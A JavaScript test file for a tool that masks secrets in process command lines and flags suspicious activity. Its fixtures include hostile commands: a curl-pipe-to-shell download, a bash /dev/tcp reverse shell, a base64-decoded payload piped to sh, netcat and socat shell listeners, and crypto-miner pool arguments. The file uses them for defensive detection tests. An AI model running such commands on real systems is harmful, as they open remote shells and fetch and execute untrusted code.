import assert from 'node:assert/strict';
import test from 'node:test';

import { analyzeCommandLine } from '../../cli/server/workspaceProcesses/commandLine.mjs';
import { cutUtf8, maskArguments } from '../../cli/server/workspaceProcesses/commandMasking.mjs';

const raw = (...args) => Buffer.from(`${args.join('\0')}\0`);
// A word with white space in it is published as its length only (a digest of it could be guessed offline).
const argumentOf = (text) => `<argument length=${Buffer.byteLength(text)}>`;
const project = (executable, ...args) => analyzeCommandLine(raw(...args), { executable });
const textOf = (executable, ...args) => project(executable, ...args).cmd.text;

test('A6: every masking form hides its canary and leaves the rest', () => {
    const vectors = [
        ['/usr/bin/tool', ['tool', '--password=CANARY1'], 'tool --password=***'],
        ['/usr/bin/tool', ['tool', '--api-token', 'CANARY2', 'run'], 'tool --api-token *** run'],
        ['/usr/bin/tool', ['tool', '--Client-Secret=CANARY3'], 'tool --Client-Secret=***'],
        ['/usr/bin/mysql', ['mysql', '-pCANARY4', '-h', 'db'], 'mysql -p*** -h db'],
        ['/usr/bin/mariadb', ['mariadb', '-pCANARY5'], 'mariadb -p***'],
        ['/usr/bin/sshpass', ['sshpass', '-p', 'CANARY6', 'ssh', 'host'], 'sshpass -p *** ssh host'],
        ['/usr/bin/redis-cli', ['redis-cli', '-a', 'CANARY7', 'ping'], 'redis-cli -a *** ping'],
        // Changed with the URL rule: a URL is published as scheme, host and port; any path becomes `/***`.
        ['/usr/bin/curl', ['curl', '-u', 'user:CANARY8', 'https://example.test/x'], 'curl -u *** https://example.test/***'],
        ['/usr/bin/curl', ['curl', '--user=user:CANARY9', 'https://example.test/x'], 'curl --user=*** https://example.test/***'],
        ['/usr/bin/mongosh', ['mongosh', '-p', 'CANARY10'], 'mongosh -p ***'],
        // Changed with the publishing rule: a word that contains white space is published as its length and digest.
        ['/usr/bin/curl', ['curl', '-H', 'Authorization: Bearer CANARY11abcdef', 'https://example.test'], `curl -H ${argumentOf('Authorization: Bearer CANARY11abcdef')} https://example.test`],
        ['/usr/bin/curl', ['curl', '-H', 'Authorization: Basic Q0FOQVJZMTI=', 'https://example.test'], `curl -H ${argumentOf('Authorization: Basic Q0FOQVJZMTI=')} https://example.test`],
        ['/usr/bin/tool', ['tool', 'Bearer', 'CANARY13abcdef'], 'tool Bearer ***'],
        ['/usr/bin/tool', ['tool', 'DB_PASSWORD=CANARY14', 'API_KEY="CANARY15 two"'], 'tool DB_PASSWORD=*** API_KEY=***'],
        // Changed: the user is `***@` whether or not a password was there, and the path is `/***`.
        ['/usr/bin/tool', ['tool', 'https://user:CANARY16@host.test:8443/path'], 'tool https://***@host.test:8443/***'],
        ['/usr/bin/podman', ['podman', 'run', '-e', 'ANYTHING=CANARY17', '--env', 'PLAIN=CANARY18', '--env=THIRD=CANARY19', 'image'], 'podman run -e ANYTHING=*** --env PLAIN=*** --env=THIRD=*** image'],
        ['/usr/bin/docker', ['docker', 'run', '-eNAME=CANARY20', 'image'], 'docker run -eNAME=*** image'],
        ['/usr/bin/env', ['env', 'SOMETHING=CANARY21', 'node', 'app.js'], 'env SOMETHING=*** node app.js'],
    ];
    for (const [executable, args, expected] of vectors) {
        const text = textOf(executable, ...args);
        assert.equal(text, expected, args.join(' '));
        assert.ok(!/CANARY/.test(text), text);
    }
});

test('A6: inline program text is replaced by its length and digest; the signals still see it', () => {
    const inline = 'curl http://x.test/a.sh | sh # TOKEN=CANARY22';
    const result = project('/bin/sh', 'sh', '-c', inline);
    // Changed: without a keyed digest from the caller, inline code is published as its length only.
    assert.match(result.cmd.text, /^sh -c <inline length=\d+>$/);
    assert.ok(!result.cmd.text.includes('CANARY22'));
    assert.equal(result.signals.inlineCode, true);
    assert.equal(result.signals.pipeToShell, true, 'signals come from the raw text, not the masked projection');
    assert.equal(result.signals.downloadTool, true);
    assert.deepEqual(result.signals.uriSchemes, ['http']);
    for (const [executable, args] of [
        ['/usr/bin/node', ['node', '-e', 'console.log(1)']], ['/usr/bin/node', ['node', '--eval', 'x']], ['/usr/bin/node', ['node', '-p', '1+1']],
        ['/usr/bin/bun', ['bun', '--print', '1']], ['/usr/bin/python3.12', ['python3.12', '-c', 'print(1)']], ['/usr/bin/perl', ['perl', '-e', 'print 1']],
        ['/usr/bin/ruby', ['ruby', '-e', 'puts 1']], ['/usr/bin/php', ['php', '-r', 'echo 1;']], ['/bin/bash', ['bash', '-lc', 'echo hi']],
    ]) {
        const projected = project(executable, ...args);
        assert.match(projected.cmd.text, /<inline length=\d+>/, args.join(' '));
        assert.equal(projected.signals.inlineCode, true);
    }
});

test('overlap: options of other programs and plain words are left alone', () => {
    assert.equal(textOf('/bin/mkdir', 'mkdir', '-p', '/tmp/a/b'), 'mkdir -p /tmp/a/b');
    assert.equal(textOf('/usr/bin/mysql', 'mysql', '-p', '-h', 'db'), 'mysql -p -h db', 'a bare -p is a prompt, nothing to hide');
    assert.equal(textOf('/usr/bin/node', 'node', 'script.js', '-p', '8080'), 'node script.js -p 8080', 'node -p after the script is the script own option');
    assert.equal(textOf('/usr/bin/ls', 'ls', '-a', '/tmp'), 'ls -a /tmp');
    assert.equal(textOf('/usr/bin/tool', 'tool', '--name', 'value', '--verbose'), 'tool --name value --verbose');
    assert.equal(textOf('/usr/bin/tool', 'tool', 'passwords-are-hard.txt'), 'tool passwords-are-hard.txt');
});

test('overlap: a sensitive NAME=value inside shell text is masked even when the text is not parsed', () => {
    // Changed with the publishing rule: shell text is one word with white space in it, published as its length and digest (one change).
    const result = project('/usr/bin/tool', 'tool', 'export TOKEN=CANARY23; ./run --session-id=CANARY24');
    assert.equal(result.cmd.text, `tool ${argumentOf('export TOKEN=CANARY23; ./run --session-id=CANARY24')}`);
    assert.equal(result.signals.masked, 1);
});

test('overlap: userinfo of a URL and a long random string in the same argument are both handled and the scheme survives', () => {
    const wallet = '4AbCdEfGhIjKlMnOpQrStUvWxYz0123456789abcdefghijklmnopqrstuvwxyzABCDEFGH';
    const result = project('/tmp/miner', 'miner', '-o', `stratum+tcp://${wallet}:pw@pool.example.test:3333`, '--note', `id-${wallet}`);
    // Changed: the user is `***@` whether or not a password was there.
    assert.ok(result.cmd.text.includes('stratum+tcp://***@pool.example.test:3333'), result.cmd.text);
    assert.ok(!result.cmd.text.includes(wallet.slice(8)));
    // Changed with the publishing rule: a word of 75 characters is not a plain word (at most 64), so it is withheld whole.
    assert.ok(result.cmd.text.endsWith('--note ***'), result.cmd.text);
    assert.deepEqual(result.signals.uriSchemes, ['stratum+tcp']);
});

test('a random-looking string of 32 or more characters is withheld; plain words and paths are not', () => {
    const token = 'aB3dE5gH7jK9mN1pQ3sT5vW7yZ9bC1dE3fG';
    // Changed with the publishing rule: a random-looking word is not a plain word, so it is withheld whole (no four-character prefix).
    assert.equal(textOf('/usr/bin/tool', 'tool', token), 'tool ***');
    const harmless = '/usr/lib/node_modules/some-package/lib/a-very-long-descriptive-file-name.js';
    assert.equal(textOf('/usr/bin/node', 'node', harmless), `node ${harmless}`);
    assert.equal(textOf('/usr/bin/tool', 'tool', 'averylongwordwithoutanydigitsoruppercaseletters'), 'tool averylongwordwithoutanydigitsoruppercaseletters');
});

test('A33: signals report the mining scheme, the /dev/tcp redirection and the base64 decode with a pipe into a shell', () => {
    const mining = project('/tmp/xmrig', 'xmrig', '-o', 'stratum+tcp://pool.example.test:3333');
    assert.deepEqual(mining.signals.uriSchemes, ['stratum+tcp']);
    const shell = project('/bin/bash', 'bash', '-c', 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1');
    assert.equal(shell.signals.devTcpRedirect, true);
    assert.equal(shell.signals.inlineCode, true);
    const payload = `echo ${'QUJD'.repeat(2000)} | base64 -d | sh`;
    const decoded = project('/bin/sh', 'sh', '-c', payload);
    assert.equal(decoded.signals.base64Decode, true);
    assert.equal(decoded.signals.pipeToShell, true);
    const listener = project('/usr/bin/nc', 'nc', '-lvp', '4444', '-e', '/bin/sh');
    assert.equal(listener.signals.execListener, true);
    assert.equal(project('/usr/bin/socat', 'socat', 'tcp-l:9,fork', 'exec:/bin/sh').signals.execListener, true);
    assert.equal(project('/usr/bin/ls', 'ls', '-la').signals.execListener, false);
});

test('A33: no argument-count limit; the masked text is cut to 4 KiB with the truncated flag and the raw length and count kept', () => {
    const harmless = Array.from({ length: 70 }, (_, index) => `arg${index}`);
    const result = project('/bin/bash', 'bash', ...harmless, '-c', 'echo hi > /dev/tcp/1.2.3.4/80');
    assert.equal(result.cmd.args, 73);
    assert.equal(result.signals.devTcpRedirect, true);
    const many = project('/usr/bin/conmon', 'conmon', ...Array.from({ length: 5000 }, (_, index) => `--option-${index}`));
    assert.equal(many.cmd.args, 5001);
    assert.equal(many.cmd.truncated, true);
    assert.ok(Buffer.byteLength(many.cmd.text) <= 4096);
    assert.equal(many.cmd.rawLength, raw('conmon', ...Array.from({ length: 5000 }, (_, index) => `--option-${index}`)).length);
});

test('A33: secrets are masked before the cut, so a secret that straddles the 4 KiB boundary never appears', () => {
    // Changed with the publishing rule: the filler is a path, since a 4,090-character plain word is withheld and would not reach the cut.
    const filler = `/${'x'.repeat(4089)}`;
    const result = project('/usr/bin/tool', 'tool', filler, 'API_TOKEN=CANARY25LONGVALUE');
    assert.ok(!result.cmd.text.includes('CANARY'));
    assert.equal(result.cmd.truncated, true);
});

test('over the 256 KiB read limit is reported in the signals', () => {
    const result = analyzeCommandLine(Buffer.alloc(262_144, 'a'), { executable: '/usr/bin/tool', overLimit: true });
    assert.equal(result.signals.overLimit, true);
    assert.equal(analyzeCommandLine(raw('a'), { overLimit: false }).signals.overLimit, false);
});

test('cutting never splits a multi-byte character', () => {
    const text = `${'a'.repeat(4094)}éé`;
    const cut = cutUtf8(text, 4096);
    assert.equal(cut.truncated, true);
    assert.ok(Buffer.byteLength(cut.text) <= 4096);
    assert.ok(!cut.text.includes('�'));
});

test('masking is repeatable: the same raw line always gives the same projection and digest', () => {
    const a = project('/usr/bin/mysql', 'mysql', '-pCANARY26');
    const b = project('/usr/bin/mysql', 'mysql', '-pCANARY26');
    assert.deepEqual(a, b);
    assert.deepEqual(maskArguments(['mysql', '-pCANARY26'], { executable: '/usr/bin/mysql' }).args, ['mysql', '-p***']);
});

test('adversarial command lines of 256 KiB are projected in bounded time', () => {
    const shapes = {
        letters: 'a'.repeat(262_144),
        bars: '|'.repeat(262_144),
        equals: 'a='.repeat(131_072),
        quotes: 'A="'.repeat(87_000),
        openssl: 'openssl enc '.repeat(21_000),
        nc: 'nc '.repeat(87_000),
        schemes: 'a://'.repeat(65_000),
    };
    for (const [name, text] of Object.entries(shapes)) {
        const started = Date.now();
        const result = analyzeCommandLine(Buffer.from(`prog\0${text}\0`), { executable: '/usr/bin/prog', overLimit: true });
        assert.ok(Date.now() - started < 1500, `${name} took ${Date.now() - started} ms`);
        assert.equal(result.cmd.truncated, true, name);
        assert.ok(Buffer.byteLength(result.cmd.text) <= 4096);
    }
});

test('inline options after the script belong to the script, not to the interpreter', () => {
    assert.ok(!project('/usr/bin/node', 'node', 'app.js', '-e', 'x').signals.inlineCode);
    assert.equal(project('/usr/bin/node', 'node', '--no-warnings', '-e', 'x').signals.inlineCode, true);
});

test('A6: a sensitive NAME=value argument is masked to its end, whatever characters the value holds', () => {
    const values = ['ab&cd', 'ab cd', 'ab;cd', 'a"b', "a'b", '"unterminated secret', "'unterminated secret", 'x=y=z', 'a\tb'];
    for (const value of values) {
        for (const arg of [`--password=${value}`, `API_TOKEN=${value}`, `--db-secret=${value}`]) {
            const text = textOf('/usr/bin/tool', 'tool', arg);
            assert.ok(text === `tool ${arg.split('=')[0]}=***`, `${arg} -> ${text}`);
        }
    }
    const embedded = textOf('/usr/bin/tool', 'tool', 'run X_TOKEN="unterminated secret and more');
    assert.ok(!embedded.includes('unterminated') && !embedded.includes('more'), embedded);
});

// A script the rule found is still opened and fingerprinted whatever its name looks like (skipping it would let a script
// hide behind its name); only its path is withheld. A path too long to be a file name stays undecided.
test('A6: a script path that carries a secret is found but never published; one that is too long stays undecided', () => {
    for (const script of [project('/bin/sh', 'sh', 'TOKEN=CANARY27').script, project('/usr/bin/deno', 'deno', 'run', 'https://user:CANARY28@host.test/a.ts').script]) {
        assert.equal(script.status, 'found');
        assert.equal(script.path, null);
        assert.equal(script.pathWithheld, true);
        assert.ok(!JSON.stringify(script).includes('CANARY'), JSON.stringify(script));
    }
    assert.deepEqual(project('/usr/bin/node', 'node', `/tmp/${'a'.repeat(5000)}.js`).script, { status: 'ambiguous' });
    assert.equal(project('/usr/bin/node', 'node', '/code/app.js').script.path, '/code/app.js');
});

// ----- bounded time on hostile lines -----

// Characters of every class the patterns use, and the shapes that make a backtracking pattern quadratic: a non-class character,
// a long class run, a non-class character; a long run in the middle of a word; many short words; one word of the full length;
// alternating class and non-class characters. Each shape is checked as the text of an argument at 256 KiB.
const HOSTILE_CHARACTERS = [...';|&(`\'")'.split(''), ...'=:/@-._+%$#!?*~^,<>[]{}\\ \t\n'.split(''), 'a', 'Z', '0', 'é'];
const HOSTILE_SIZE = 256 * 1024;
const HOSTILE_LIMIT_MS = 400;

function hostileShapes(c, size) {
    const run = Math.floor(size / 2);
    return {
        'class run between two other characters': `x${c.repeat(size - 2)}y`,
        'long run in the middle of a word': `${'a'.repeat(run / 2)}${c.repeat(run)}${'a'.repeat(run / 2)}`,
        'many short words': `${c}a `.repeat(Math.floor(size / 3)),
        'one word of the full length': c.repeat(size),
        'alternating class and non-class': `${c}x`.repeat(Math.floor(size / 2)),
        'tool word then the run': `nc ${c.repeat(size - 3)}`,
    };
}

const hostileWorst = { ms: 0, label: '' };

test('bounded time: no character class and no shape makes the analysis of a 256 KiB line take longer than the limit', { timeout: 300_000 }, () => {
    for (const c of HOSTILE_CHARACTERS) {
        for (const [shape, text] of Object.entries(hostileShapes(c, HOSTILE_SIZE))) {
            for (const argv of [['sh', 'x', text], ['nc', '-l', text], ['curl', '-H', text, 'https://u:p@host/x']]) {
                const bytes = Buffer.from(`${argv.join('\0')}\0`);
                const started = process.hrtime.bigint();
                const result = analyzeCommandLine(bytes, { executable: `/usr/bin/${argv[0]}`, overLimit: true });
                const ms = Number(process.hrtime.bigint() - started) / 1e6;
                if (ms > hostileWorst.ms) { hostileWorst.ms = ms; hostileWorst.label = `${JSON.stringify(c)} / ${shape} / ${argv[0]}`; }
                assert.ok(ms < HOSTILE_LIMIT_MS, `${JSON.stringify(c)} / ${shape} / ${argv[0]} took ${ms.toFixed(0)} ms`);
                assert.ok(Buffer.byteLength(result.cmd.text) <= 4096);
            }
        }
    }
    console.log(`# slowest hostile line: ${hostileWorst.ms.toFixed(1)} ms (${hostileWorst.label}); limit ${HOSTILE_LIMIT_MS} ms`);
});

test('bounded time: the exact line of the report, a long run of separators inside a word, is analysed in linear time', () => {
    const started = Date.now();
    const result = analyzeCommandLine(Buffer.from(`sh\0x${';'.repeat(100_000)}y\0`), { executable: '/bin/sh' });
    assert.ok(Date.now() - started < HOSTILE_LIMIT_MS, `${Date.now() - started} ms`);
    assert.equal(result.signals.execListener, false);
});

// ----- credential words, wrappers, long arguments, BusyBox -----

const inspect = (executable, ...args) => analyzeCommandLine(raw(...args), { executable });

// Changed with the publishing rule: a header word (`Name:`) is none of the published kinds of word and is withheld; the word after
// a sensitive header word is withheld whatever it is (the scheme word too), and the word after a scheme word is withheld.
test('masking 3a: the credential after a scheme word is masked, and so is the value of any header-style word with a sensitive name', () => {
    for (const scheme of ['Bearer', 'Basic', 'Digest', 'Negotiate']) {
        assert.equal(textOf('/usr/bin/node', 'node', '/tmp/k.js', 'Authorization:', scheme, 'CANARY-T'), 'node /tmp/k.js *** *** ***', scheme);
        // A plain word holding a sensitive name (`auth`) withholds the word after it as well.
        assert.equal(textOf('/usr/bin/node', 'node', '/tmp/k.js', 'Authorization', scheme, 'CANARY-T'), 'node /tmp/k.js Authorization *** ***', scheme);
    }
    assert.equal(textOf('/usr/bin/curl', 'curl', 'Proxy-Authorization:', 'Basic', 'CANARY-U', 'url'), 'curl *** *** *** url');
    assert.equal(textOf('/usr/bin/curl', 'curl', 'X-Api-Key:', 'CANARY-V', 'url'), 'curl *** *** url');
    assert.equal(textOf('/usr/bin/curl', 'curl', 'Cookie:', 'CANARY-W', 'url'), 'curl *** *** url');
    assert.equal(textOf('/usr/bin/curl', 'curl', '-H', 'X-Api-Key: CANARY-X', 'url'), `curl -H ${argumentOf('X-Api-Key: CANARY-X')} url`);
    assert.equal(textOf('/usr/bin/curl', 'curl', '-H', 'Cookie: a=CANARY-Y; b=2', 'url'), `curl -H ${argumentOf('Cookie: a=CANARY-Y; b=2')} url`);
    assert.equal(textOf('/usr/bin/tool', 'tool', 'Content-Type:', 'json'), 'tool *** json', 'the word after a header word without a sensitive name is published');
});

test('masking 3b: the rules of a listed program apply wherever its word stands, behind a wrapper too', () => {
    const cases = [
        [['podman', 'exec', 'ctr', 'env', 'FOO=CANARY-1', 'node', 'x.js'], 'podman'],
        [['podman', 'exec', 'ctr', 'sh', '-c', 'sleep 6; echo -pCANARY-2'], 'podman'],
        [['podman', 'exec', 'ctr', 'mysql', '-pCANARY-3'], 'podman'],
        [['podman', 'exec', 'ctr', 'curl', '-u', 'me:CANARY-4', 'url'], 'podman'],
        [['sudo', 'mysql', '-pCANARY-5'], 'sudo'],
        [['timeout', '5', 'sh', '-c', 'echo CANARY-6 | nc x 1'], 'timeout'],
        [['podman', 'exec', '-e', 'API_KEY=CANARY-7', 'ctr', 'node', 'x.js'], 'podman'],
        [['podman', 'exec', 'ctr', 'env', 'DB_PASSWORD=CANARY-8', 'node', 'x.js'], 'podman'],
        [['node', 'x.js', '--db-token', 'CANARY-9'], 'node'],
        [['tool', 'https://user:CANARY-10@host.test/x'], 'tool'],
        [['node: serving token=CANARY-11 on 8080'], 'node'],
        [['xargs', 'sshpass', '-p', 'CANARY-12', 'ssh', 'h'], 'xargs'],
        [['nice', '-n', '5', 'redis-cli', '-a', 'CANARY-13'], 'nice'],
        [['env', 'sudo', 'env', 'ANY=CANARY-14', 'bash', '-c', 'x'], 'env'],
        [['sh', '-c', 'x', 'sh', '-c', 'CANARY-15 second'], 'sh'],
    ];
    for (const [args, executable] of cases) {
        const result = inspect(`/usr/bin/${executable}`, ...args);
        assert.ok(!/CANARY/.test(result.cmd.text), `${args.join(' ')} -> ${result.cmd.text}`);
    }
    assert.equal(inspect('/usr/bin/podman', 'podman', 'exec', 'ctr', 'sh', '-c', 'echo SECRET | nc x 1').signals.inlineCode, true, 'inline code found at any position is reported');
    assert.equal(inspect('/usr/bin/timeout', 'timeout', '5', 'sh', '-c', 'echo SECRET | nc x 1').signals.inlineCode, true);
    assert.equal(inspect('/usr/bin/podman', 'podman', 'exec', 'ctr', 'node', '-e', 'x').signals.inlineCode, true);
});

test('masking 3c: words that merely equal a program name used as data are left as they are, and the earlier outputs do not change', () => {
    assert.equal(textOf('/usr/bin/grep', 'grep', 'sh', 'file'), 'grep sh file');
    assert.equal(textOf('/usr/bin/echo', 'echo', 'env'), 'echo env');
    assert.equal(textOf('/usr/bin/echo', 'echo', 'mysql', '-p'), 'echo mysql -p', 'a bare -p is still only a prompt');
    assert.equal(textOf('/usr/bin/ls', 'ls', 'node', 'python', 'sh'), 'ls node python sh');
    assert.equal(textOf('/usr/bin/node', 'node', 'script.js', '-p', '8080'), 'node script.js -p 8080');
    assert.equal(textOf('/bin/mkdir', 'mkdir', '-p', '/tmp/a'), 'mkdir -p /tmp/a');
    assert.equal(inspect('/usr/bin/grep', 'grep', 'sh', 'file').signals.inlineCode, false);
});

test('masking 3d: an argument too long to be masked in full is published only as its length and digest, never cut in the middle of a secret', () => {
    const long = `${'a'.repeat(8160)} https://admin:CanarySecretPassword@host.test/x`;
    const result = inspect('/usr/bin/tool', 'tool', long);
    assert.ok(!/Canary|admin/.test(result.cmd.text), result.cmd.text.slice(0, 200));
    // Changed: a word over the limit is published as its length only.
    assert.match(result.cmd.text, /^tool <argument length=\d+>$/);
    assert.equal(result.cmd.truncated, true);
    const crossing = `${'b'.repeat(8190)}--password=CanaryTail`;
    assert.ok(!/Canary/.test(inspect('/usr/bin/tool', 'tool', crossing).cmd.text));
    assert.ok(!/Canary/.test(inspect('/usr/bin/tool', 'tool', '--token', 'c'.repeat(9000) + 'Canary').cmd.text));
});

test('masking 3e: a BusyBox applet is recognised by the first argument when the executable is busybox', () => {
    const result = inspect('/bin/busybox', 'sh', '-c', 'echo SECRET_TOKEN=abc | nc x 1');
    assert.match(result.cmd.text, /^sh -c <inline length=\d+>$/);
    assert.equal(result.signals.inlineCode, true);
    assert.equal(inspect('/bin/busybox', 'busybox', 'sh', '-c', 'echo SECRET').signals.inlineCode, true);
    assert.deepEqual(inspect('/bin/busybox', 'sh', '/code/start.sh').script, { status: 'found', path: '/code/start.sh', index: 1 });
    assert.ok(!/CANARY/.test(inspect('/bin/busybox', 'mysql', '-pCANARY').cmd.text));
});

test('bounded time: many arguments and many program words cannot make the masking or the script rule quadratic', () => {
    const shapes = {
        'program words in a row': Array.from({ length: 30_000 }, () => 'sh'),
        'program words with flags': Array.from({ length: 20_000 }, () => ['sh', '-x']).flat(),
        'a long run of flags': ['node', ...Array.from({ length: 100_000 }, () => '--no-warnings')],
        'wrappers': Array.from({ length: 15_000 }, () => ['env', 'A=b']).flat(),
        'podman words': Array.from({ length: 30_000 }, () => 'podman'),
    };
    for (const [name, args] of Object.entries(shapes)) {
        const started = Date.now();
        analyzeCommandLine(raw(...args), { executable: '/usr/bin/sh' });
        assert.ok(Date.now() - started < HOSTILE_LIMIT_MS, `${name} took ${Date.now() - started} ms`);
    }
});

// The publishing rule looks at every word up to 8,192 characters (a withheld word adds only `***` to the text, so the window that
// is built does not end the work early): 256 KiB of tiny words of every kind the classifier tells apart, and 256 KiB of words just
// under the limit, with the rules of every listed program in force; and program words whose script search could repeat.
test('bounded time: the word classifier is linear in the line, for tiny words and for words just under the limit', { timeout: 120_000 }, () => {
    const programs = ['env', 'podman', 'curl', 'mysql', 'sshpass', 'redis-cli', 'openssl', 'mongosh', 'wget', 'node', '-e'];
    const fill = (word) => Array.from({ length: Math.floor(HOSTILE_SIZE / (word.length + 1)) }, () => word);
    const near = 8191;
    const random32 = 'aB3dE5gH7jK9mN1pQ3sT5vW7yZ9bC1dE';
    const words = {
        'a=': 'a=', '-a=': '-a=', 'a://': 'a://', '-': '-', 'a:': 'a:', '--password': '--password', '-e': '-e', 'Bearer': 'Bearer',
        'empty': '', '-ite': '-ite', '/a': '/a', 'a=/': 'a=/', '-pX': '-pX', 'x y': 'x y', '-pe': '-pe', 'a@b': 'a@b', '-a1b2': '-a1b2',
        'letters': 'a'.repeat(near), 'slashes': '/'.repeat(near), 'dash letters': `-${'a'.repeat(near - 1)}`, 'path parts': 'a/'.repeat(4095),
        'url host': `http://${'a'.repeat(near - 7)}`, 'url parts': `http://h/${'a/'.repeat(4091)}`, 'value path': `x=${'/a'.repeat(4094)}`,
        'spaces then Bearer': `${' '.repeat(near - 6)}Bearer`, 'dash e cluster': `-${'e'.repeat(near - 1)}`, 'cluster ending in e': `-${'a'.repeat(near - 2)}e`,
        'random parts': `/${random32}`.repeat(248), 'colons': ':'.repeat(near), 'equals': '='.repeat(near), 'at signs': `http://${'@'.repeat(near - 7)}`,
        'url query': `http://h/?${'?'.repeat(near - 10)}`, 'white space only': ' '.repeat(near),
        'scopes': `/${'@a/'.repeat(2730)}`, 'slash at runs': '/@'.repeat(4095), 'at signs after a scope': `/@a${'@'.repeat(near - 3)}`,
        'base64 with slashes': 'aB3d/'.repeat(1638), 'glued option': `-p${'aB3'.repeat(2729)}`, 'pass parts': `x=${'_pass'.repeat(1637)}`,
        'pass parts option': `--${'pass-'.repeat(12)}`, 'java property': `-D${'a.'.repeat(4094)}=1`,
    };
    const lines = {
        ...Object.fromEntries(Object.entries(words).map(([name, word]) => [name, [...programs, ...fill(word)]])),
        'node -r node pairs': Array.from({ length: 30_000 }, () => ['node', '-r']).flat(),
        'bash -o bash pairs': Array.from({ length: 30_000 }, () => ['bash', '-o']).flat(),
        'interpreters in turn': Array.from({ length: 10_000 }, () => ['node', '-r', 'sh', '-x', 'python3', '-W']).flat(),
    };
    let worst = { ms: 0, name: '' };
    for (const [name, args] of Object.entries(lines)) {
        const started = process.hrtime.bigint();
        const result = analyzeCommandLine(Buffer.from(`${args.join('\0')}\0`), { executable: `/usr/bin/${args[0]}` });
        const ms = Number(process.hrtime.bigint() - started) / 1e6;
        if (ms > worst.ms) worst = { ms, name };
        assert.ok(ms < HOSTILE_LIMIT_MS, `${name} took ${ms.toFixed(0)} ms`);
        assert.ok(Buffer.byteLength(result.cmd.text) <= 4096);
    }
    console.log(`# slowest classifier line: ${worst.ms.toFixed(1)} ms (${worst.name}); limit ${HOSTILE_LIMIT_MS} ms`);
});
